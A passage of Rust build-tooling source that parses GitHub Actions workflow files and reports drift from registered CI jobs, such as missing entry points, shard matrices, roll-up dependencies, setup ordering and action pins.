//! Workflow ↔ `ci-job` drift check.
//!
//! Every job in the checked workflows must run its checks through exactly one
//! `cargo xtask ci-job <its name>` step, every registered entry point must have its job, and a
//! job the gate map selects must take its decision from the `changes` selector job, which asks
//! the map — otherwise the local run and the hosted run test different things and a local green
//! says nothing about CI. The `ci-result` roll-up needs every other job and fails on any failure,
//! so a skipped job never blocks a merge. A workflow holding a per-push job never runs on a push:
//! a merge into main runs only the cache warm (DL-676 item 7).
//! Setup — a step named as setup, or a repository-local composite action — must come before the
//! entry point, a local action must not call xtask itself, and each job's `runs-on` must match its
//! registered host, because that host decides which jobs act runs. No workflow, publishing ones
//! included, may run on a floating `-latest` label: that is a range, not a pin (DL-357).
//!
//! One kind of job cannot call its entry point: a job that judges a pull request must not run code
//! from it, and calling xtask means building the branch. Such a job is registered as an inline
//! script, and is held to the function its registration names instead.
//!
//! The workspace carries no YAML parser, so this is a strict line parser for the block-style
//! subset the workflows use. Anything it does not recognise is an error, never a guess.

use std::path::Path;

use anyhow::{Context, Result, bail};

use crate::action_pins;
// The checkout the key's manifests are read from, and the toolchain whose rustc the key hashes.
use crate::action_pins::{CHECKOUT_ACTION, TOOLCHAIN_ACTION};
use crate::ci_job::{
    self, Hosted, JOBS, ROLLUP_JOB, ROLLUP_RESULTS, ROLLUP_SCRIPT, SELECTOR_JOB, TEST_PACKAGES_ENV,
};
use crate::gate_map;

/// Step names a non-entry `run:` step may carry: runner setup, never a check.
const SETUP_PREFIXES: [&str; 3] = ["Install ", "Prepare ", "Free runner disk"];
/// Rustup components that are also registered tool names, so this rule can match one. The
/// toolchain action installs the minimal profile, so a job running one whose YAML never declares
/// it is red on the runner.
///
/// Its reach is exactly these two names, not every component: `llvm-tools-preview` is the one this
/// repo depends on and never declares, and cargo-llvm-cov adds it itself under `CI`. Widening the
/// rule to see it needs the registry to say which tools are components, not a longer list here.
const COMPONENTS: [&str; 2] = ["rustfmt", "clippy"];

#[derive(Clone, Debug, Default)]
pub struct Step {
    pub name: Option<String>,
    pub run: Option<String>,
    pub uses: Option<String>,
    pub id: Option<String>,
    pub if_expr: Option<String>,
    pub working_directory: Option<String>,
    pub continue_on_error: Option<String>,
    /// The step's `with:` inputs, as written, values unquoted.
    pub with: Vec<(String, String)>,
    /// The step's own `env:` entries, as written, values unquoted.
    pub env: Vec<(String, String)>,
}

impl Step {
    /// A repository-local action (`uses: ./…`): setup by rule, its body checked by
    /// [`local_action_problems`].
    fn local_action(&self) -> Option<&str> {
        self.uses.as_deref().filter(|u| u.starts_with("./"))
    }
}

#[derive(Clone, Debug, Default)]
pub struct Job {
    pub id: String,
    pub runs_on: Option<String>,
    pub needs: Vec<String>,
    pub if_expr: Option<String>,
    pub body: String,
    pub steps: Vec<Step>,
    /// The job's `strategy:` block, when it has one.
    pub strategy: Option<Strategy>,
    /// The reusable workflow a job-level `uses:` calls, when the job is such a call.
    pub uses: Option<String>,
    /// The job's own `env:` entries, as written, values unquoted.
    pub env: Vec<(String, String)>,
}

/// A job's `strategy:`: its own keys, and the keys directly under `matrix:` with their values as
/// written (a block value below a key reads as empty).
#[derive(Clone, Debug, Default)]
pub struct Strategy {
    pub keys: Vec<(String, String)>,
    pub matrix: Vec<(String, String)>,
    /// Every line under `matrix:` at any depth, comment removed, `include:` entries included:
    /// a `runs-on` built from a matrix key takes its values from these.
    pub matrix_lines: Vec<String>,
}

#[derive(Debug, Default)]
pub struct Workflow {
    /// The top-level `name:`, which `workflow_run` matches a workflow by.
    pub name: Option<String>,
    pub on_block: Vec<String>,
    /// The `on:` block's lines with their indent, which [`events`] reads the triggers from.
    pub on_lines: Vec<(usize, String)>,
    /// What follows `on:` on its own line, comment removed: `push`, `[push, pull_request]` or a
    /// flow mapping. Empty for the block form.
    pub on_value: String,
    pub jobs: Vec<Job>,
}

/// `s` split at each top-level `sep`: one outside quotes and brackets. `None` when a bracket or
/// quote is left open, which no reader should guess past.
fn split_flow(s: &str, sep: char) -> Option<Vec<String>> {
    let mut out = Vec::new();
    let mut depth = 0usize;
    let mut quote: Option<char> = None;
    let mut cur = String::new();
    for c in s.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            (None, '"' | '\'') => quote = Some(c),
            (None, '[' | '{') => depth += 1,
            (None, ']' | '}') => depth = depth.checked_sub(1)?,
            (None, c) if c == sep && depth == 0 => {
                out.push(std::mem::take(&mut cur));
                continue;
            }
            _ => {}
        }
        cur.push(c);
    }
    (quote.is_none() && depth == 0).then(|| {
        out.push(cur);
        out
    })
}

/// One event name, as a scalar or a mapping key: a plain word, quotes allowed.
fn event_name(raw: &str) -> Result<String> {
    let name = unquote(raw.trim());
    if name.is_empty() || !name.bytes().all(|b| b.is_ascii_lowercase() || b == b'_') {
        bail!("`{}` is not an event name", raw.trim());
    }
    Ok(name)
}

/// The key of one flow-mapping entry (`push: {…}`, `push:`, or a bare `push`).
fn flow_key(entry: &str) -> Result<String> {
    let e = entry.trim();
    match action_pins::mapping_colon(e) {
        Some(c) => event_name(&e[..c]),
        None => event_name(e),
    }
}

/// The events the workflow's `on:` names, in every form GitHub accepts: a scalar (`on: push`), a
/// flow sequence (`on: [push, pull_request]`), a flow mapping (`on: {push: {branches: [main]}}`),
/// a block sequence (`- push`) or a block mapping (`push:` with its filters below). Anything else
/// is an error, never an empty list: a trigger this cannot read is one no rule here checks.
pub fn events(wf: &Workflow) -> Result<Vec<String>> {
    let v = wf.on_value.trim();
    let block: Vec<&(usize, String)> = wf
        .on_lines
        .iter()
        .filter(|(_, t)| !t.is_empty() && !t.starts_with('#'))
        .collect();
    if !v.is_empty() {
        if !block.is_empty() {
            bail!("`on: {v}` has a block below it as well");
        }
        if let Some(inner) = v.strip_prefix('[') {
            let inner = inner
                .strip_suffix(']')
                .with_context(|| format!("`on: {v}` opens a sequence it never closes"))?;
            let items = split_flow(inner, ',')
                .with_context(|| format!("`on: {v}` has an unbalanced bracket or quote"))?;
            return items
                .iter()
                .filter(|i| !i.trim().is_empty())
                .map(|i| event_name(i))
                .collect();
        }
        if let Some(inner) = v.strip_prefix('{') {
            let inner = inner
                .strip_suffix('}')
                .with_context(|| format!("`on: {v}` opens a mapping it never closes"))?;
            let entries = split_flow(inner, ',')
                .with_context(|| format!("`on: {v}` has an unbalanced bracket or quote"))?;
            return entries
                .iter()
                .filter(|e| !e.trim().is_empty())
                .map(|e| flow_key(e))
                .collect();
        }
        return Ok(vec![event_name(v)?]);
    }
    let Some(ki) = block.first().map(|(i, _)| *i) else {
        bail!("`on:` names no trigger");
    };
    let mut out = Vec::new();
    for (indent, text) in block.into_iter().filter(|(i, _)| *i == ki) {
        let t = match action_pins::comment_at(text) {
            Some(c) => text[..c].trim_end(),
            None => text.as_str(),
        };
        if let Some(item) = t.strip_prefix("- ") {
            out.push(event_name(item)?);
        } else if t == "-" {
            bail!("line at indent {indent}: an empty sequence item under `on:`");
        } else {
            let c = action_pins::mapping_colon(t)
                .with_context(|| format!("`{t}` under `on:` is neither `- event` nor `event:`"))?;
            out.push(event_name(&t[..c])?);
        }
    }
    Ok(out)
}

struct Line<'a> {
    no: usize,
    indent: usize,
    text: &'a str,
}

impl Line<'_> {
    fn significant(&self) -> bool {
        !self.text.is_empty() && !self.text.starts_with('#')
    }
}

fn lines(src: &str) -> Result<Vec<Line<'_>>> {
    src.lines()
        .enumerate()
        .map(|(i, raw)| {
            let body = raw.trim_start_matches(' ');
            if body.starts_with('\t') {
                bail!("line {}: tab indentation", i + 1);
            }
            Ok(Line {
                no: i + 1,
                indent: raw.len() - body.len(),
                text: body.trim_end(),
            })
        })
        .collect()
}

fn split_key(text: &str) -> Option<(&str, &str)> {
    if let Some(k) = text.strip_suffix(':') {
        return Some((k, ""));
    }
    let (k, v) = text.split_once(": ")?;
    Some((k, v.trim()))
}

fn unquote(v: &str) -> String {
    for q in ['"', '\''] {
        if v.len() >= 2 && v.starts_with(q) && v.ends_with(q) {
            return v[1..v.len() - 1].to_owned();
        }
    }
    v.to_owned()
}

/// The lines after `lines[start]` indented deeper than `indent`, up to the next significant
/// line that is not.
fn block<'a, 'b>(ls: &'b [Line<'a>], start: usize, indent: usize) -> &'b [Line<'a>] {
    let end = ls[start + 1..]
        .iter()
        .position(|l| l.significant() && l.indent <= indent)
        .map_or(ls.len(), |p| start + 1 + p);
    &ls[start + 1..end]
}

/// The top-level keys this parser reads a block from. Each must be spelled exactly bare: any other
/// spelling is refused, never read as absent — a `jobs` block read as absent is a workflow with
/// zero jobs, and zero jobs owe no entry point.
const READ_KEYS: [&str; 2] = ["on", "jobs"];

/// A top-level line's key and its value, trailing comment removed. The key is kept as written.
fn top_key(l: &Line<'_>) -> Result<(String, String)> {
    let t = match action_pins::comment_at(l.text) {
        Some(i) => l.text[..i].trim_end(),
        None => l.text,
    };
    let Some(c) = action_pins::mapping_colon(t) else {
        bail!(
            "line {}: `{}` is not a `key:` line this parser can read",
            l.no,
            l.text
        );
    };
    let (key, value) = (&t[..c], t[c + 1..].trim());
    let bare = unquote(key.trim());
    if let Some(want) = READ_KEYS.iter().find(|k| k.eq_ignore_ascii_case(&bare)) {
        let exact = key == *want && (*want != "jobs" || value.is_empty());
        if !exact {
            bail!(
                "line {}: `{}` may be the `{want}` key, but not in the one spelling this parser \
                 reads; write it as `{want}:`{}",
                l.no,
                l.text,
                if *want == "jobs" {
                    " with the jobs on the lines below"
                } else {
                    ""
                }
            );
        }
    }
    Ok((key.to_owned(), value.to_owned()))
}

pub fn parse(src: &str) -> Result<Workflow> {
    if let Some((no, why)) = action_pins::yaml_refusals(src).into_iter().next() {
        bail!("line {no}: {why}");
    }
    let ls = lines(src)?;
    let mut wf = Workflow::default();
    let mut seen = std::collections::BTreeSet::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        if l.indent != 0 {
            bail!("line {}: unexpected indentation at top level", l.no);
        }
        let (key, value) = top_key(l)?;
        if !seen.insert(unquote(key.trim())) {
            bail!(
                "line {}: top-level key `{key}` appears twice; which one GitHub reads is not \
                 this parser's to guess",
                l.no
            );
        }
        let body = block(&ls, i, 0);
        match key.as_str() {
            "on" => {
                wf.on_block = body.iter().map(|b| b.text.to_owned()).collect();
                wf.on_lines = body.iter().map(|b| (b.indent, b.text.to_owned())).collect();
                wf.on_value = value;
            }
            "jobs" => wf.jobs = parse_jobs(body)?,
            "name" => wf.name = Some(unquote(&value)),
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(wf)
}

fn parse_jobs(ls: &[Line<'_>]) -> Result<Vec<Job>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let ji = first.indent;
    let mut jobs = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        let Some((id, "")) = split_key(l.text).filter(|_| l.indent == ji) else {
            bail!("line {}: expected a job id at indent {ji}", l.no);
        };
        let body = block(ls, i, ji);
        jobs.push(parse_job(id, body)?);
        i += 1 + body.len();
    }
    Ok(jobs)
}

fn parse_job(id: &str, ls: &[Line<'_>]) -> Result<Job> {
    let mut job = Job {
        id: id.to_owned(),
        body: ls.iter().map(|l| l.text).collect::<Vec<_>>().join("\n"),
        ..Job::default()
    };
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        bail!("job {id} is empty");
    };
    let ki = first.indent;
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let (key, value) =
            split_key(l.text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "needs" if value.is_empty() => {
                for item in body.iter().filter(|b| b.significant()) {
                    let v = item
                        .text
                        .strip_prefix("- ")
                        .with_context(|| format!("line {}: expected `- job`", item.no))?;
                    job.needs.push(unquote(v));
                }
            }
            "needs" => {
                let v = value.trim_start_matches('[').trim_end_matches(']');
                job.needs = v
                    .split(',')
                    .map(|s| unquote(s.trim()))
                    .filter(|s| !s.is_empty())
                    .collect();
            }
            "if" => job.if_expr = Some(unquote(value)),
            "runs-on" => job.runs_on = Some(unquote(value)),
            "uses" => job.uses = Some(unquote(value)),
            "steps" => job.steps = parse_steps(body)?,
            "strategy" => job.strategy = Some(parse_strategy(body)?),
            "env" => {
                job.env = mapping(body)?
                    .into_iter()
                    .map(|(k, v, _)| (k, unquote(&v)))
                    .collect();
            }
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(job)
}

/// The `key: value` lines of `ls` at its first significant indent, each with its block below.
fn mapping<'b, 'a>(ls: &'b [Line<'a>]) -> Result<Vec<(String, String, &'b [Line<'a>])>> {
    let Some(ki) = ls.iter().find(|l| l.significant()).map(|l| l.indent) else {
        return Ok(Vec::new());
    };
    let mut out = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let text = match action_pins::comment_at(l.text) {
            Some(c) => l.text[..c].trim_end(),
            None => l.text,
        };
        let (key, value) =
            split_key(text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        out.push((key.to_owned(), value.to_owned(), body));
        i += 1 + body.len();
    }
    Ok(out)
}

fn parse_strategy(ls: &[Line<'_>]) -> Result<Strategy> {
    let mut s = Strategy::default();
    for (key, value, body) in mapping(ls)? {
        if key == "matrix" {
            s.matrix = mapping(body)?.into_iter().map(|(k, v, _)| (k, v)).collect();
            s.matrix_lines = body
                .iter()
                .filter(|l| l.significant())
                .map(|l| match action_pins::comment_at(l.text) {
                    Some(c) => l.text[..c].trim_end().to_owned(),
                    None => l.text.to_owned(),
                })
                .collect();
        }
        s.keys.push((key, value));
    }
    Ok(s)
}

fn parse_steps(ls: &[Line<'_>]) -> Result<Vec<Step>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let si = first.indent;
    let ki = si + 2;
    let mut steps: Vec<Step> = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let text = if l.indent == si {
            let rest = l
                .text
                .strip_prefix("- ")
                .with_context(|| format!("line {}: expected a `- ` step item", l.no))?;
            steps.push(Step::default());
            rest
        } else if l.indent == ki {
            l.text
        } else {
            bail!("line {}: unexpected indentation inside steps", l.no);
        };
        let step = steps
            .last_mut()
            .with_context(|| format!("line {}: key before any step item", l.no))?;
        let (key, value) =
            split_key(text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "name" => step.name = Some(unquote(value)),
            "run" if value.starts_with('|') || value.starts_with('>') => {
                let indent = body
                    .iter()
                    .find(|b| b.significant())
                    .map_or(0, |b| b.indent);
                // A comment at or above the key's indent belongs to the next step, not the script.
                let text: Vec<String> = body
                    .iter()
                    .filter(|b| !(b.text.starts_with('#') && b.indent <= ki))
                    .map(|b| {
                        if b.text.is_empty() {
                            String::new()
                        } else {
                            format!("{}{}", " ".repeat(b.indent.saturating_sub(indent)), b.text)
                        }
                    })
                    .collect();
                step.run = Some(text.join("\n").trim().to_owned());
            }
            "run" => step.run = Some(unquote(value)),
            "uses" => step.uses = Some(unquote(value)),
            "id" => step.id = Some(unquote(value)),
            "if" => step.if_expr = Some(unquote(value)),
            "working-directory" => step.working_directory = Some(unquote(value)),
            "continue-on-error" => step.continue_on_error = Some(unquote(value)),
            "with" | "env" => {
                if !value.is_empty() {
                    bail!(
                        "line {}: write `{key}:` as a block, one `key: value` a line",
                        l.no
                    );
                }
                let pairs = mapping(body)?
                    .into_iter()
                    .map(|(k, v, _)| (k, unquote(v.trim())))
                    .collect();
                if key == "with" {
                    step.with = pairs;
                } else {
                    step.env = pairs;
                }
            }
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(steps)
}

/// The exact `if:` a path-filtered job carries. `!cancelled()` keeps it alive when the selector
/// fails, and `!= 'false'` makes a missing output run the job rather than skip it: a skipped job
/// reports success to a required check, so the fail-safe direction is to run.
pub fn filtered_if(key: &str) -> String {
    format!("${{{{ !cancelled() && needs.{SELECTOR_JOB}.outputs.{key} != 'false' }}}}")
}

fn selector_output(key: &str) -> String {
    format!("{key}: ${{{{ steps.select.outputs.{key} }}}}")
}

/// The selector output naming the hosted test job's packages, and the env line its entry step
/// reads it through.
const TEST_PACKAGES_OUTPUT: &str = "test_packages";

fn test_packages_env() -> String {
    format!("{TEST_PACKAGES_ENV}: ${{{{ needs.{SELECTOR_JOB}.outputs.{TEST_PACKAGES_OUTPUT} }}}}")
}

/// A sharded job's rule: its shard count, the constant holding it, and the variable its entry
/// step reads its `<index>/<total>` through.
struct Shards {
    n: u32,
    constant: &'static str,
    env: &'static str,
}

/// The sharded jobs.
fn shards(id: &str) -> Option<Shards> {
    let (n, constant, env) = match id {
        ci_job::E2E => (ci_job::E2E_SHARDS, "E2E_SHARDS", ci_job::E2E_SHARD_ENV),
        ci_job::E2E_FULL => (
            ci_job::E2E_FULL_SHARDS,
            "E2E_FULL_SHARDS",
            ci_job::E2E_SHARD_ENV,
        ),
        ci_job::FRONTEND_UNIT => (
            ci_job::FRONTEND_UNIT_SHARDS,
            "FRONTEND_UNIT_SHARDS",
            ci_job::FRONTEND_UNIT_SHARD_ENV,
        ),
        ci_job::TEST => (ci_job::TEST_SHARDS, "TEST_SHARDS", ci_job::TEST_SHARD_ENV),
        _ => return None,
    };
    Some(Shards { n, constant, env })
}

/// The env line each shard's entry step reads its `<index>/<total>` through.
fn shard_env(var: &str, n: u32) -> String {
    format!("{var}: ${{{{ matrix.shard }}}}/{n}")
}

/// The name a sharded job carries, its total in it so a stale one is visible.
fn shard_name(id: &str, n: u32) -> String {
    let shard = format!("shard ${{{{ matrix.shard }}}}/{n}");
    if id == ci_job::FRONTEND_UNIT {
        format!("name: frontend unit (app vitest · mobile vitest · {shard})")
    } else if id == ci_job::TEST {
        format!("name: test (nextest · {shard})")
    } else {
        format!("name: {id} (Playwright · {shard})")
    }
}

/// Problems with a hosted sharded job's sharding into `n`. Its matrix is one key, `shard`, listing
/// exactly `1..=n`: a shard missing from the list is a part of the matrix no runner runs, and an
/// extra key, `include` or `exclude` reshapes the shards out of this rule's sight. The total each
/// shard is handed is the same number, or some tests run twice and others never. `fail-fast` is
/// off so one red shard cannot cancel the others' verdicts, and the name carries the total so a
/// stale one is visible. A roll-up needing the job covers every shard: a matrix job's result is
/// all of its shards'.
fn shard_problems(file: &str, job: &Job, n: u32) -> Vec<String> {
    let rule = shards(&job.id);
    let constant = rule.as_ref().map_or("its shard constant", |r| r.constant);
    let var = rule.as_ref().map_or(ci_job::E2E_SHARD_ENV, |r| r.env);
    let mut out = Vec::new();
    let mut say = |what: String| {
        out.push(format!(
            "{file}: job `{}` {what} ({constant} = {n} in xtask/src/ci_job.rs)",
            job.id
        ))
    };
    let list: Vec<String> = (1..=n).map(|i| i.to_string()).collect();
    let want_matrix = vec![("shard".to_owned(), format!("[{}]", list.join(", ")))];
    match &job.strategy {
        None => say("must shard by a `strategy:` matrix".to_owned()),
        Some(s) => {
            if s.matrix != want_matrix {
                say(format!(
                    "must carry exactly `matrix: {{ shard: {} }}`, found {:?}",
                    want_matrix[0].1, s.matrix
                ));
            }
            let fail_fast = s.keys.iter().find(|(k, _)| k == "fail-fast");
            if fail_fast.map(|(_, v)| v.as_str()) != Some("false") {
                say("must set `fail-fast: false`, so one red shard never cancels the rest".into());
            }
            let other: Vec<&str> = s
                .keys
                .iter()
                .map(|(k, _)| k.as_str())
                .filter(|k| !["fail-fast", "matrix"].contains(k))
                .collect();
            if !other.is_empty() {
                say(format!("must not set {other:?} in its strategy"));
            }
        }
    }
    let env = shard_env(var, n);
    let env_lines: Vec<&str> = job
        .body
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with(&format!("{var}:")))
        .collect();
    if env_lines != [env.as_str()] {
        say(format!(
            "must pass `{env}` to its entry point once, found {env_lines:?}"
        ));
    }
    // The nightly full set exists to explain failures, so it keeps their protocol capture; a pull
    // request's run pays for no capture.
    let (capture_var, on) = crate::gate_flakes::E2E_PROTOCOL_CAPTURE;
    let capture = format!("{capture_var}: \"{on}\"");
    let capture_lines: Vec<&str> = job
        .body
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with(&format!("{capture_var}:")))
        .collect();
    let want_capture: &[&str] = if job.id == ci_job::E2E_FULL {
        &[capture.as_str()]
    } else {
        &[]
    };
    if capture_lines != want_capture {
        say(format!(
            "must declare {want_capture:?} for the e2e protocol capture, found {capture_lines:?}"
        ));
    }
    let name = shard_name(&job.id, n);
    if !job.body.lines().any(|l| l.trim() == name) {
        say(format!("must be named `{name}`"));
    }
    out
}

/// The exact `if:` the roll-up carries: it runs whatever its needs ended as.
pub const ROLLUP_IF: &str = "${{ always() }}";

/// Problems with the roll-up job: it needs every other job, runs always, takes no action, and
/// runs only [`ROLLUP_SCRIPT`] over [`ROLLUP_RESULTS`].
fn rollup_problems(file: &str, wf: &Workflow, job: &Job) -> Vec<String> {
    let mut out = Vec::new();
    for other in wf.jobs.iter().filter(|j| j.id != job.id) {
        if !job.needs.contains(&other.id) {
            out.push(format!(
                "{file}: `{ROLLUP_JOB}` must `needs: {}`, or that job's failure never blocks a \
                 merge",
                other.id
            ));
        }
    }
    if job.if_expr.as_deref() != Some(ROLLUP_IF) {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must carry `if: {ROLLUP_IF}`, found {:?}",
            job.if_expr
        ));
    }
    if job.steps.iter().any(|s| s.uses.is_some()) {
        out.push(format!("{file}: `{ROLLUP_JOB}` takes no action"));
    }
    let scripts: Vec<&str> = job.steps.iter().filter_map(|s| s.run.as_deref()).collect();
    if scripts != [ROLLUP_SCRIPT] {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must run exactly the roll-up script in xtask/src/ci_job.rs, \
             found {scripts:?}"
        ));
    }
    if !job.body.lines().any(|l| l.trim() == ROLLUP_RESULTS) {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must set `{ROLLUP_RESULTS}`"
        ));
    }
    out.extend(
        (!job
            .runs_on
            .as_deref()
            .is_some_and(|r| r.starts_with("ubuntu-")))
        .then(|| {
            format!(
                "{file}: `{ROLLUP_JOB}` must run on `ubuntu-*`, found {:?}",
                job.runs_on
            )
        }),
    );
    out
}

/// The events whose runs can carry a required check: a workflow-level path filter there skips the
/// whole run, and a skipped workflow leaves its checks pending, blocking the merge. A push-only or
/// scheduled workflow gates nothing, so a filter there only saves a run nobody waits on.
const MERGE_GATE_EVENTS: [&str; 3] = ["pull_request", "pull_request_target", "merge_group"];

/// Every workflow-level `paths:` or `paths-ignore:` filter in `wf`'s `on:`, block or flow form, as
/// written.
fn path_filters(wf: &Workflow) -> Vec<String> {
    let block = wf
        .on_block
        .iter()
        .map(|line| line.trim_start_matches("- "))
        .filter(|t| t.starts_with("paths:") || t.starts_with("paths-ignore:"))
        .map(str::to_owned);
    let flow = ["paths:", "paths-ignore:"]
        .into_iter()
        .filter(|key| wf.on_value.contains(key))
        .map(str::to_owned);
    block.chain(flow).collect()
}

/// The workspace suites load Playwright from the app install, after language-server setup.
fn playwright_prerequisite_problems(file: &str, job: &Job) -> Vec<String> {
    if ![
        (ci_job::CI_WORKFLOW, "test"),
        (ci_job::COVERAGE_WORKFLOW, "coverage"),
    ]
    .contains(&(file, job.id.as_str()))
    {
        return Vec::new();
    }
    let mut out = Vec::new();
    let mut say = |why: String| {
        out.push(format!(
            "{file}: job `{}` Playwright prerequisite: {why}",
            job.id
        ));
    };
    let servers = job.steps.iter().position(|s| {
        s.uses
            .as_deref()
            .is_some_and(|u| label(u) == "./.github/actions/language-servers")
    });
    let pnpm = job.steps.iter().position(|s| {
        s.uses.as_deref().is_some_and(|u| {
            let target = label(u);
            target == "pnpm/action-setup" || target.starts_with("pnpm/action-setup@")
        })
    });
    let install = job.steps.iter().position(|s| {
        s.run
            .as_deref()
            .is_some_and(|r| r.starts_with("pnpm install"))
    });
    let entry = format!("cargo xtask ci-job {}", job.id);
    let checks = job
        .steps
        .iter()
        .position(|s| s.run.as_deref() == Some(entry.as_str()));
    if checks.is_none() {
        say(format!(
            "missing entry point; add `{entry}` after the app install"
        ));
    }
    for (name, at) in [
        ("language-servers", servers),
        ("pnpm/action-setup", pnpm),
        ("app install", install),
        ("entry point", checks),
    ] {
        match at {
            None => say(format!(
                "missing {name}; add an unconditional step before `{entry}`"
            )),
            Some(at) if job.steps[at].if_expr.is_some() => say(format!(
                "{name} at step {} is conditional; remove its `if:`",
                at + 1
            )),
            Some(_) => {}
        }
        if let Some(at) = at
            && job.steps[at]
                .continue_on_error
                .as_deref()
                .is_some_and(|value| value != "false")
        {
            say(format!(
                "{name} at step {} permits failure through `continue-on-error`; remove it or set it to false",
                at + 1
            ));
        }
    }
    if let Some(at) = pnpm {
        let step = &job.steps[at];
        let pin = "pnpm/action-setup@ea17c68df8912ef543352723c149a84f56e3d413";
        if step.uses.as_deref().map(label).as_deref() != Some(pin) {
            say(format!(
                "pnpm/action-setup has wrong pin {:?}; use `{pin}`",
                step.uses
            ));
        }
        if with_value(step, "package_json_file").as_deref() != Some("app/package.json") {
            say("pnpm/action-setup has missing or wrong `package_json_file`; set `with.package_json_file: app/package.json`".into());
        }
    }
    if let Some(at) = install {
        let step = &job.steps[at];
        if step.run.as_deref() != Some("pnpm install --frozen-lockfile") {
            say(format!(
                "app install has wrong command {:?}; run exactly `pnpm install --frozen-lockfile`",
                step.run
            ));
        }
        if step.working_directory.as_deref() != Some("app") {
            say(format!(
                "app install has missing or wrong `working-directory` {:?}; set `working-directory: app`",
                step.working_directory
            ));
        }
    }
    // Compare all pairs so a missing intermediate step cannot hide a second ordering defect.
    let ordered = [
        ("language-servers", servers),
        ("pnpm/action-setup", pnpm),
        ("app install", install),
        ("entry point", checks),
    ];
    for (i, (before, a)) in ordered.iter().enumerate() {
        for (after, b) in &ordered[i + 1..] {
            if let (Some(a), Some(b)) = (a, b)
                && a >= b
            {
                say(format!(
                    "{before} is after {after}; move {before} before {after}"
                ));
            }
        }
    }
    out
}

/// Problems with `wf` (the text of workflow file `file`) against the registered jobs.
pub fn problems(file: &str, wf: &Workflow) -> Vec<String> {
    let mut out = Vec::new();
    // A workflow whose triggers cannot be read is held to the rule: it may be a merge gate.
    let gates_merges = events(wf).map_or(true, |ev| {
        ev.iter().any(|e| MERGE_GATE_EVENTS.contains(&e.as_str()))
    });
    if gates_merges {
        for t in path_filters(wf) {
            out.push(format!(
                "{file}: workflow-level `{t}` filters CI in a way the gate map cannot see, \
                 and on a pull request or the merge queue a filtered-out run leaves its \
                 required check pending; the one change map is xtask/src/gate_map.rs"
            ));
        }
    }
    let holds_per_push = JOBS.iter().any(|j| j.workflow == file && j.per_push);
    match events(wf) {
        _ if !holds_per_push => {}
        Ok(ev) if ev.iter().any(|e| e == "push") => out.push(format!(
            "{file}: it runs on `push`, so a merge into main re-runs its checks; a merge runs \
             only the cache warm (DL-676 item 7)"
        )),
        Ok(_) => {}
        Err(e) => out.push(format!(
            "{file}: its `on:` triggers cannot be read, so whether a merge re-runs its checks is \
             unknown: {e:#}"
        )),
    }
    let mapped = gate_map::mapped_jobs();
    let filtered: Vec<_> = JOBS
        .iter()
        .filter(|j| j.workflow == file && mapped.contains(&j.name))
        .collect();

    for job in &wf.jobs {
        out.extend(playwright_prerequisite_problems(file, job));
        if job.id == ROLLUP_JOB {
            out.extend(rollup_problems(file, wf, job));
            continue;
        }
        if let Some(Hosted::InlineScript(script_problems)) = ci_job::job(&job.id)
            .filter(|j| j.workflow == file)
            .map(|j| j.hosted)
        {
            out.extend(inline_script_problems(file, job, script_problems));
            out.extend(host_problem(file, job));
            continue;
        }
        let run_steps: Vec<&Step> = job.steps.iter().filter(|s| s.run.is_some()).collect();
        let entry = if job.id == SELECTOR_JOB {
            "cargo xtask gate-plan --github-output ".to_owned()
        } else if ci_job::job(&job.id).is_some_and(|j| j.workflow == file) {
            format!("cargo xtask ci-job {}", job.id)
        } else {
            out.push(format!(
                "{file}: job `{}` has no `cargo xtask ci-job` entry point",
                job.id
            ));
            continue;
        };
        let is_entry = |s: &Step| {
            let run = s.run.as_deref().unwrap_or("");
            if job.id == SELECTOR_JOB {
                run.starts_with(&entry)
            } else {
                run == entry
            }
        };
        let entries = run_steps.iter().filter(|s| is_entry(s)).count();
        if entries != 1 {
            out.push(format!(
                "{file}: job `{}` must run `{}` in exactly one step, found {entries}",
                job.id,
                entry.trim_end()
            ));
        }
        for s in run_steps.iter().filter(|s| !is_entry(s)) {
            let name = s.name.as_deref().unwrap_or("<unnamed>");
            let run = s.run.as_deref().unwrap_or("");
            if !SETUP_PREFIXES.iter().any(|p| name.starts_with(p)) || run.contains("xtask") {
                out.push(format!(
                    "{file}: job `{}` step `{name}` runs `{}` outside its entry point; \
                     checks belong in `cargo xtask ci-job {}`, and a setup step's name starts \
                     with one of {SETUP_PREFIXES:?}",
                    job.id,
                    run.lines().next().unwrap_or(""),
                    job.id
                ));
            }
        }
        // Setup after the entry point would run after the checks it exists to serve: a language
        // server installed after `ci-job test` is one the tests never had.
        if let Some(at) = job.steps.iter().position(is_entry) {
            for s in &job.steps[at + 1..] {
                let setup = s.local_action().or_else(|| {
                    s.run
                        .as_ref()
                        .and(s.name.as_deref())
                        .filter(|n| SETUP_PREFIXES.iter().any(|p| n.starts_with(p)))
                });
                if let Some(what) = setup {
                    out.push(format!(
                        "{file}: job `{}` runs setup `{what}` after its entry point; setup \
                         belongs before `{}`",
                        job.id,
                        entry.trim_end()
                    ));
                }
            }
        }
